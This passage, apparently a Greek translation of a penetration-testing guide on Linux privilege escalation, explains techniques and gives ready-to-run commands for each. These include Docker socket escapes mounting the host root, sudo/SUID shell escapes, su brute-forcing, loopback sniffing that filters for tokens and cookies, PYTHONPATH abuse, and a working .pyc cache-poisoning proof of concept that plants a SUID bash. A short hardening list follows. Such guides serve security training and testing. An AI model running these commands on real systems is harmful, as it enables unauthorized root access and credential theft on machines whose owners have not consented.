Αν έχετε δικαίωμα εγγραφής στο Docker socket, μπορείτε να κλιμακώσετε τα προνόμιά σας χρησιμοποιώντας τις ακόλουθες εντολές:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Αυτές οι εντολές σάς επιτρέπουν να εκτελέσετε ένα container με πρόσβαση επιπέδου root στο σύστημα αρχείων του host.

#### <span class="translation-source-anchor" id="απευθείας-χρήση-του-docker-api"></span><span class="translation-source-anchor" id="using-docker-api-directly"></span>**Χρήση του Docker API απευθείας**

Σε περιπτώσεις όπου το Docker CLI δεν είναι διαθέσιμο, το Docker socket μπορεί και πάλι να χρησιμοποιηθεί καταχρηστικά μέσω ακατέργαστου HTTP πάνω από το Unix socket. Η πιο αξιόπιστη διαδικασία είναι:

- δημιουργήστε ένα βοηθητικό container μεγάλης διάρκειας με το ριζικό σύστημα αρχείων του host προσαρτημένο μέσω bind mount
- εκκινήστε το
- δημιουργήστε ένα instance `exec` μέσα σε αυτό το βοηθητικό container
- εκκινήστε το instance `exec` και διαβάστε την έξοδό του μέσω του API

**Λίστα εικόνων Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Δημιουργήστε και εκκινήστε ένα βοηθητικό container**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Δημιουργήστε ένα στιγμιότυπο exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Εκκινήστε το instance εκτέλεσης και διαβάστε την έξοδο**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Αυτό το μοτίβο είναι συνήθως πιο αξιόπιστο από το να προσπαθείτε να χειριστείτε το `attach` χειροκίνητα με `socat` ή `nc -U`. Μόλις μπορέσετε να δημιουργήσετε ένα βοηθητικό container με `/:/host`, μπορείτε να χρησιμοποιήσετε επιπλέον εντολές `exec` για να διαβάσετε αρχεία όπως το `/host/root/...`, να προσθέσετε κλειδιά SSH στο `/host/root/.ssh` ή να τροποποιήσετε αρχεία εκκίνησης του host.

### <span class="translation-source-anchor" id="others"></span>Άλλα

Σημειώστε ότι, αν έχετε δικαιώματα εγγραφής στο socket του Docker επειδή **ανήκετε στην ομάδα `docker`**, έχετε [**περισσότερους τρόπους να κλιμακώσετε τα προνόμιά σας**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Αν το [**Docker API ακούει σε μια θύρα**, μπορεί επίσης να είστε σε θέση να το παραβιάσετε](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Δείτε **περισσότερους τρόπους διαφυγής από containers ή κατάχρησης των container runtimes για κλιμάκωση προνομίων** στο:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="κλιμάκωση-προνομίων-μέσω-containerd-ctr"></span><span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Κλιμάκωση προνομίων με το Containerd (ctr)

Αν διαπιστώσετε ότι μπορείτε να χρησιμοποιήσετε την εντολή **`ctr`**, διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να την εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="κλιμάκωση-προνομίων-μέσω-runc"></span><span class="translation-source-anchor" id="runc-privilege-escalation"></span>Κλιμάκωση προνομίων με το **RunC**

Αν διαπιστώσετε ότι μπορείτε να χρησιμοποιήσετε την εντολή **`runc`**, διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να την εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

Το D-Bus είναι ένα εξελιγμένο **σύστημα επικοινωνίας μεταξύ διεργασιών (IPC)** που επιτρέπει στις εφαρμογές να αλληλεπιδρούν και να μοιράζονται δεδομένα αποτελεσματικά. Σχεδιασμένο με γνώμονα τα σύγχρονα συστήματα Linux, προσφέρει ένα στιβαρό πλαίσιο για διαφορετικές μορφές επικοινωνίας μεταξύ εφαρμογών.<sup>[[16]](#references)</sup>

Το σύστημα είναι ευέλικτο και υποστηρίζει βασική επικοινωνία IPC που ενισχύει την ανταλλαγή δεδομένων μεταξύ διεργασιών, θυμίζοντας **βελτιωμένα UNIX domain sockets**. Επιπλέον, διευκολύνει τη μετάδοση συμβάντων ή σημάτων, προωθώντας την απρόσκοπτη ενοποίηση μεταξύ των στοιχείων του συστήματος. Για παράδειγμα, ένα σήμα από έναν Bluetooth daemon σχετικά με μια εισερχόμενη κλήση μπορεί να κάνει ένα πρόγραμμα αναπαραγωγής μουσικής να σιγάσει τον ήχο, βελτιώνοντας την εμπειρία του χρήστη. Επιπλέον, το D-Bus υποστηρίζει ένα σύστημα απομακρυσμένων αντικειμένων, απλοποιώντας τα αιτήματα προς υπηρεσίες και τις κλήσεις μεθόδων μεταξύ εφαρμογών και διευκολύνοντας διαδικασίες που παραδοσιακά ήταν περίπλοκες.

Το D-Bus λειτουργεί βάσει ενός **μοντέλου αποδοχής/απόρριψης**, διαχειριζόμενο τα δικαιώματα των μηνυμάτων (κλήσεις μεθόδων, εκπομπές σημάτων κ.λπ.) με βάση το αθροιστικό αποτέλεσμα των κανόνων πολιτικής που ταιριάζουν. Αυτές οι πολιτικές καθορίζουν τις αλληλεπιδράσεις με το bus, επιτρέποντας ενδεχομένως την κλιμάκωση προνομίων μέσω της εκμετάλλευσης αυτών των δικαιωμάτων.

Παρατίθεται ένα παράδειγμα τέτοιας πολιτικής στο `/etc/dbus-1/system.d/wpa_supplicant.conf`, το οποίο περιγράφει τα δικαιώματα του χρήστη root να κατέχει το `fi.w1.wpa_supplicant1`, να στέλνει μηνύματα προς αυτό και να λαμβάνει μηνύματα από αυτό.

Οι πολιτικές χωρίς καθορισμένο χρήστη ή ομάδα ισχύουν καθολικά, ενώ οι πολιτικές με περιβάλλον «default» ισχύουν για όλους όσοι δεν καλύπτονται από άλλες, πιο συγκεκριμένες πολιτικές.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Μάθετε πώς να απαριθμήσετε και να εκμεταλλευτείτε μια επικοινωνία D-Bus εδώ:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Δίκτυο**

Είναι πάντα χρήσιμο να απαριθμήσετε το δίκτυο και να εξακριβώσετε τη θέση του μηχανήματος μέσα σε αυτό.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Γενική απαρίθμηση

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Αν μια ενεργή καταχώριση στο `/etc/inetd.conf` εκτελεί το GNU Inetutils `telnetd` ως root, ελέγξτε την έκδοση του ρυθμισμένου εκτελέσιμου αρχείου και την τοπική θύρα ακρόασης, ακόμη κι όταν η θύρα είναι δεσμευμένη μόνο στο loopback. Οι εκδόσεις 1.9.3 έως και 2.7 του GNU Inetutils είχαν μια [παράκαμψη της αυθεντικοποίησης του telnet](https://seclists.org/oss-sec/2026/q1/89), κατά την οποία η τιμή `USER` που παρείχε ο πελάτης έφτανε στο `login -f` (CVE-2026-24061). Μια διεργασία ή μια συμβολοσειρά έκδοσης αποτελεί ένδειξη· επιβεβαιώστε την κατάσταση των διορθώσεων του προμηθευτή και ποιος daemon εκτελείται πράγματι, προτού θεωρήσετε ότι υπάρχει έκθεση. Ο [οδηγός Telnet](../../../network-services-pentesting/pentesting-telnet.md) περιέχει περισσότερες λεπτομέρειες.

### <span class="translation-source-anchor" id="γρήγορη-αρχική-διαλογή-φιλτραρίσματος-εξερχόμενης-κίνησης"></span><span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Γρήγορη αρχική αξιολόγηση του φιλτραρίσματος εξερχόμενης κίνησης

Αν ο κεντρικός υπολογιστής μπορεί να εκτελεί εντολές αλλά οι συνδέσεις επιστροφής αποτυγχάνουν, διακρίνετε γρήγορα αν πρόκειται για φιλτράρισμα DNS, μεταφοράς, proxy ή δρομολόγησης:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Ανοιχτές θύρες

Ελέγχετε πάντα τις υπηρεσίες δικτύου που εκτελούνται στο μηχάνημα και με τις οποίες δεν μπορούσατε να αλληλεπιδράσετε πριν αποκτήσετε πρόσβαση σε αυτό:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Ταξινομήστε τις υπηρεσίες που αναμένουν συνδέσεις ανάλογα με τη διεύθυνση στην οποία έχουν δεσμευτεί:

- `0.0.0.0` / `[::]`: εκτεθειμένες σε όλες τις τοπικές διεπαφές.
- `127.0.0.1` / `::1`: προσβάσιμες μόνο τοπικά (καλές υποψήφιες για διοχέτευση μέσω tunnel ή προώθηση θυρών).
- Συγκεκριμένες εσωτερικές διευθύνσεις IP (π.χ. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): συνήθως προσβάσιμες μόνο από εσωτερικά τμήματα δικτύου.

### <span class="translation-source-anchor" id="ροή-εργασίας-διαλογής-υπηρεσιών-μόνο-τοπικής-πρόσβασης"></span><span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Διαδικασία διαλογής υπηρεσιών προσβάσιμων μόνο τοπικά

Όταν αποκτάτε πρόσβαση σε έναν host, οι υπηρεσίες που είναι δεσμευμένες στο `127.0.0.1` συχνά γίνονται για πρώτη φορά προσβάσιμες από το shell σας. Μια σύντομη τοπική διαδικασία είναι η εξής:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-ως-σαρωτής-δικτύου-λειτουργία-μόνο-δικτύου"></span><span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>Το LinPEAS ως σαρωτής δικτύου (λειτουργία μόνο δικτύου)

Πέρα από τους τοπικούς ελέγχους κλιμάκωσης προνομίων, το linPEAS μπορεί να λειτουργήσει ως στοχευμένος σαρωτής δικτύου. Χρησιμοποιεί τα διαθέσιμα εκτελέσιμα στο `$PATH` (συνήθως `fping`, `ping`, `nc`, `ncat`) και δεν εγκαθιστά εργαλεία.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Αν χρησιμοποιήσετε το `-d`, το `-p` ή το `-i` χωρίς το `-t`, το linPEAS λειτουργεί αποκλειστικά ως σαρωτής δικτύου (παραλείποντας τους υπόλοιπους ελέγχους κλιμάκωσης προνομίων).

### <span class="translation-source-anchor" id="sniffing"></span>Υποκλοπή δικτυακής κίνησης

Ελέγξτε αν μπορείτε να υποκλέψετε δικτυακή κίνηση. Αν μπορείτε, ίσως καταφέρετε να αποκτήσετε διαπιστευτήρια.

```
timeout 1 tcpdump
```

Γρήγοροι πρακτικοί έλεγχοι:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Το loopback (`lo`) είναι ιδιαίτερα χρήσιμο μετά την εκμετάλλευση, επειδή πολλές υπηρεσίες προσβάσιμες μόνο εσωτερικά εκθέτουν εκεί tokens/cookies/διαπιστευτήρια:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Καταγράψτε τώρα, αναλύστε αργότερα:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Χρήστες

### <span class="translation-source-anchor" id="γενική-enumeration"></span><span class="translation-source-anchor" id="generic-enumeration-1"></span>Γενική απαρίθμηση

Ελέγξτε **ποιος** είστε, ποια **προνόμια** έχετε, ποιοι **χρήστες** υπάρχουν στα συστήματα, ποιοι μπορούν να **συνδεθούν** και ποιοι έχουν **προνόμια root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Μεγάλο UID

Ορισμένες εκδόσεις Linux επηρεάζονταν από ένα σφάλμα που επιτρέπει σε χρήστες με **UID > INT_MAX** να αποκτήσουν αυξημένα προνόμια. Περισσότερες πληροφορίες: [εδώ](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [εδώ](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) και [εδώ](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Εκμεταλλευτείτε το** χρησιμοποιώντας: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Ομάδες

Ελέγξτε αν είστε **μέλος κάποιας ομάδας** που θα μπορούσε να σας παραχωρήσει προνόμια root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Πρόχειρο

Ελέγξτε αν υπάρχει κάτι ενδιαφέρον στο πρόχειρο (αν είναι δυνατόν)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Πολιτική κωδικών πρόσβασης

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Γνωστοί κωδικοί πρόσβασης

Αν **γνωρίζετε κάποιον κωδικό πρόσβασης** στο περιβάλλον, **δοκιμάστε να συνδεθείτε ως κάθε χρήστης** χρησιμοποιώντας τον.

### <span class="translation-source-anchor" id="su-brute"></span>Brute-force με su

Αν δεν σας πειράζει να προκαλέσετε πολύ θόρυβο και τα εκτελέσιμα αρχεία `su` και `timeout` υπάρχουν στον υπολογιστή, μπορείτε να δοκιμάσετε να κάνετε brute-force στους χρήστες με το [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Το [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) με την παράμετρο `-a` δοκιμάζει επίσης να κάνει brute-force στους χρήστες.

## <span class="translation-source-anchor" id="καταχρήσεις-writable-path"></span><span class="translation-source-anchor" id="writable-path-abuses"></span>Καταχρήσεις εγγράψιμου PATH

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Αν διαπιστώσετε ότι μπορείτε να **γράψετε μέσα σε κάποιον φάκελο του $PATH**, ενδέχεται να μπορέσετε να κλιμακώσετε τα προνόμιά σας **δημιουργώντας μια κερκόπορτα μέσα στον εγγράψιμο φάκελο** με το όνομα κάποιας εντολής που πρόκειται να εκτελεστεί από διαφορετικό χρήστη (ιδανικά από τον root) και η οποία **δεν φορτώνεται από φάκελο που προηγείται** του εγγράψιμου φακέλου σας στο $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO και SUID

Ενδέχεται να σας επιτρέπεται να εκτελέσετε κάποια εντολή χρησιμοποιώντας το sudo ή η εντολή να έχει το bit suid. Ελέγξτε το με:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Ορισμένες **μη αναμενόμενες εντολές σάς επιτρέπουν να διαβάζετε ή/και να γράφετε αρχεία ή ακόμη και να εκτελείτε μια εντολή**.<sup>[[8]](#references)</sup> Για παράδειγμα:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Η ρύθμιση του sudo μπορεί να επιτρέπει σε έναν χρήστη να εκτελεί κάποια εντολή με τα δικαιώματα άλλου χρήστη χωρίς να γνωρίζει τον κωδικό πρόσβασης.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Σε αυτό το παράδειγμα, ο χρήστης `demo` μπορεί να εκτελέσει το `vim` ως `root`. Πλέον είναι πολύ εύκολο να αποκτήσει πρόσβαση σε ένα shell, είτε προσθέτοντας ένα κλειδί SSH στον κατάλογο root είτε καλώντας το `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="μη-quoted-σύγκριση-bash-σε-sudo-script"></span><span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Σύγκριση Bash χωρίς εισαγωγικά σε script sudo

Στο Bash, το δεξί μέρος της έκφρασης `[[ "$protected" == $candidate ]]` ερμηνεύεται ως μοτίβο. Αν ένα script sudo που μπορεί να εκτελεστεί ως root παίρνει την τιμή του `candidate` από αρχείο που ελέγχει ο χρήστης που το καλεί, μια τιμή όπως `prefix*` μπορεί να ταιριάξει με την αρχή μιας προστατευμένης συμβολοσειράς. Διαφορετικές διαδρομές επιτυχίας και σφάλματος μπορεί τότε να δημιουργήσουν έναν oracle για την αποκάλυψη προθεμάτων. Βάλτε το δεξί μέρος σε εισαγωγικά (`[[ "$protected" == "$candidate" ]]`) όταν επιδιώκεται κυριολεκτική ισότητα. Εξετάστε τα πραγματικά ορίσματα του sudo, την προέλευση της εισόδου και την παρατηρήσιμη συμπεριφορά κάθε κλάδου πριν θεωρήσετε ότι μια σύγκριση χωρίς εισαγωγικά μπορεί να αξιοποιηθεί. Το [εγχειρίδιο GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) ορίζει αυτή τη συμπεριφορά αντιστοίχισης μοτίβων.

### <span class="translation-source-anchor" id="αρχεία-project-prusaslicer-μέσω-sudo"></span><span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Αρχεία έργου PrusaSlicer υπό sudo

Μια άδεια sudo χωρίς περιορισμούς για εκτέλεση του `prusaslicer` ή του `prusa-slicer` ως root χρειάζεται εξέταση, αν ο χρήστης που καλεί την εντολή μπορεί να επιλέξει το έργο `.3mf` που θα επεξεργαστεί το slicer. Ένα έργο μπορεί να περιέχει script μετεπεξεργασίας που εκτελείται κατά την εξαγωγή G-code· ειδικά διαμορφωμένα έργα θα μπορούσαν να εκτελέσουν εντολές στο PrusaSlicer έως και την έκδοση 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Επιβεβαιώστε τον ισχύοντα κανόνα sudo, την έκδοση του εκτελέσιμου αρχείου και τις διορθώσεις του προμηθευτή, την προέλευση του έργου και το αν εκτελείται η σχετική διαδρομή εξαγωγής, προτού συμπεράνετε ότι μπορεί να παρακαμφθεί το όριο προνομίων. Ένα όρισμα που καθορίζει σταθερά το έργο ή μια ισχύουσα πολιτική `NOEXEC` μπορεί να αλλάξει το αποτέλεσμα. Το γεγονός και μόνο ότι το slicer είναι εγκατεστημένο δεν τεκμηριώνει διαδρομή κλιμάκωσης προνομίων.

### SETENV

Αυτή η οδηγία επιτρέπει στον χρήστη να **ορίσει μια μεταβλητή περιβάλλοντος** κατά την εκτέλεση μιας εντολής:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Αυτό το παράδειγμα, **βασισμένο στο μηχάνημα Admirer του HTB**, ήταν **ευάλωτο** σε **κατάχρηση του PYTHONPATH**, επιτρέποντας τη φόρτωση μιας αυθαίρετης βιβλιοθήκης Python κατά την εκτέλεση του script ως root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="δηλητηρίαση-εγγράψιμου-__pycache__--pyc-σε-εισαγωγές-python-που-επιτρέπονται-από-το-sudo"></span><span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Παραποίηση εγγράψιμου `__pycache__` / `.pyc` σε εισαγωγές Python που επιτρέπονται μέσω sudo

Αν ένα **σενάριο Python που επιτρέπεται να εκτελείται μέσω sudo** εισάγει ένα module του οποίου ο κατάλογος package περιέχει ένα **εγγράψιμο `__pycache__`**, ενδέχεται να μπορείτε να αντικαταστήσετε το αποθηκευμένο στην cache `.pyc` και να εκτελέσετε κώδικα ως ο προνομιούχος χρήστης κατά την επόμενη εισαγωγή.<sup>[[30]](#references)</sup>

- Γιατί λειτουργεί:
  - Το CPython αποθηκεύει bytecode caches στο `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - Ο interpreter επικυρώνει την **κεφαλίδα** (magic number και μεταδεδομένα χρονικής σήμανσης ή hash που συνδέονται με τον πηγαίο κώδικα) και στη συνέχεια εκτελεί το marshaled αντικείμενο κώδικα που είναι αποθηκευμένο μετά από αυτήν.
  - Αν μπορείτε να **διαγράψετε και να δημιουργήσετε ξανά** το αποθηκευμένο στην cache αρχείο επειδή ο κατάλογος είναι εγγράψιμος, μπορείτε να αντικαταστήσετε ένα `.pyc` που ανήκει στον root αλλά δεν είναι εγγράψιμο.
- Τυπική διαδρομή:
  - Το `sudo -l` εμφανίζει ένα σενάριο Python ή wrapper που μπορείτε να εκτελέσετε ως root.
  - Αυτό το σενάριο εισάγει ένα τοπικό module από το `/opt/app/`, το `/usr/local/lib/...` κ.λπ.
  - Ο κατάλογος `__pycache__` του εισαγόμενου module είναι εγγράψιμος από τον χρήστη σας ή από όλους.

Γρήγορη απαρίθμηση:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Αν μπορείτε να επιθεωρήσετε το script που εκτελείται με αυξημένα προνόμια, εντοπίστε τα modules που εισάγει και τη διαδρομή της cache τους:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Διαδικασία εκμετάλλευσης:

1. Εκτελέστε μία φορά το script που επιτρέπεται μέσω sudo, ώστε η Python να δημιουργήσει το κανονικό αρχείο cache, αν δεν υπάρχει ήδη.
2. Διαβάστε τα πρώτα 16 bytes από το κανονικό `.pyc` και επαναχρησιμοποιήστε τα στο κακόβουλο αρχείο.
3. Μεταγλωττίστε ένα αντικείμενο κώδικα με το payload, περάστε το από `marshal.dumps(...)`, διαγράψτε το αρχικό αρχείο cache και δημιουργήστε το ξανά με το αρχικό header και το κακόβουλο bytecode σας.
4. Εκτελέστε ξανά το script που επιτρέπεται μέσω sudo, ώστε το import να εκτελέσει το payload σας ως root.

Σημαντικές σημειώσεις:

- Η επαναχρησιμοποίηση του αρχικού header είναι καθοριστική, επειδή η Python ελέγχει τα metadata της cache σε σχέση με το αρχείο πηγαίου κώδικα, όχι αν το σώμα του bytecode αντιστοιχεί πράγματι στον πηγαίο κώδικα.
- Αυτό είναι ιδιαίτερα χρήσιμο όταν το αρχείο πηγαίου κώδικα ανήκει στον root και δεν είναι εγγράψιμο, αλλά ο κατάλογος `__pycache__` που το περιέχει είναι.
- Τα `PYTHONDONTWRITEBYTECODE=1` και `python -B` εμποδίζουν την Python να γράψει νέα αρχεία `.pyc`· **δεν** την εμποδίζουν να φορτώσει μια ήδη έγκυρη cache που έχει αντικατασταθεί από επιτιθέμενο. Το κρίσιμο όριο είναι αν ένας χρήστης με χαμηλότερα προνόμια μπορεί να αντικαταστήσει μια cache που το import με αυξημένα προνόμια θα αποδεχτεί. Η Python ελέγχει τα metadata χρονικής σήμανσης/μεγέθους ή hash πριν φορτώσει bytecode από την cache. Δείτε την [τεκμηρίωση της Python για τα import](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) και την [τεκμηρίωση της γραμμής εντολών](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Ελάχιστη μορφή proof-of-concept:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Σκλήρυνση:

- Βεβαιωθείτε ότι κανένας κατάλογος στη διαδρομή εισαγωγής Python που χρησιμοποιείται με αυξημένα προνόμια δεν είναι εγγράψιμος από χρήστες με περιορισμένα προνόμια, συμπεριλαμβανομένου του `__pycache__`.
- Ελέγξτε την ιδιοκτησία και τα δικαιώματα των καταλόγων cache, συμπεριλαμβανομένων των υπαρχόντων αρχείων `.pyc`. Η απενεργοποίηση της εγγραφής bytecode μπορεί να περιορίσει τη δημιουργία νέων αρχείων cache, αλλά δεν εξουδετερώνει ένα υπάρχον αρχείο cache που μπορεί να αντικατασταθεί.
- Αντιμετωπίστε τα τοπικά Python modules και τους καταλόγους cache στους οποίους επιτρέπεται η εγγραφή όπως θα αντιμετωπίζατε shell scripts ή κοινόχρηστες βιβλιοθήκες στις οποίες επιτρέπεται η εγγραφή και οι οποίες εκτελούνται από τον root.

